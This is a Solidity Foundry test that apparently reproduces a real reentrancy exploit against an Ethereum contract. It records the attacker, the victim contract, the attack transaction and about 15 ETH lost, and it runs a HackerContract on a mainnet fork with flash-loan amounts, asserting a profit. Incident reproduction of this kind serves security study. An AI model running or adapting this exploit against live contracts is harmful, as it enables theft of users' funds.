
// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import {Test, console} from "forge-std/Test.sol";
import "../src/HackerContract.sol";

// @KeyInfo - Total Lost : ~15 Ether$
// Attacker : 0x0348d20b74ddc0ac9bfc3626e06d30bb6fac213b
// Attack Contract : 0xed42cb11b9d03c807ed1ba9c2ed1d3ba5bf37340
// Vulnerable Contract : 0xf2919D1D80Aff2940274014bef534f7791906FF2
// Attack Tx : 0xd4fafa1261f6e4f9c8543228a67caf9d02811e4ad3058a2714323964a8db61f6
// Attack Block : 16288200
// Chain : Ethereum
// Vulnerability : Reentrancy

// @Info
// Vulnerable Contract Code : https://etherscan.io/address/0xf2919d1d80aff2940274014bef534f7791906ff2#code

// @Analysis
// Twitter BlockSec : https://x.com/BlockSecTeam/status/1608372475225866240



// forge test --match-contract ExploitTest -vvvv --fork-url mainnet --fork-block-number 16288199
  contract ExploitTest is Test {

    HackerContract hack;
    function setUp() public 
    {
        uint amountFlashloan = 72.5 ether;
        uint amount1 = 22 ether;
        uint amount2 = 50.5 ether;

        hack = new HackerContract(amountFlashloan, amount1, amount2);
    }


     function test_Hack() public {


        uint EThBalanceBeforeHack = address(hack).balance;
        // Run hack
        hack.Hack();
        uint EThBalanceAfterHack = address(hack).balance;

        // check profit
        uint profit = EThBalanceAfterHack - EThBalanceBeforeHack;
        console.log("Profit in ETH :", profit / 1e18);
        assertGt(profit, 0);

    }

}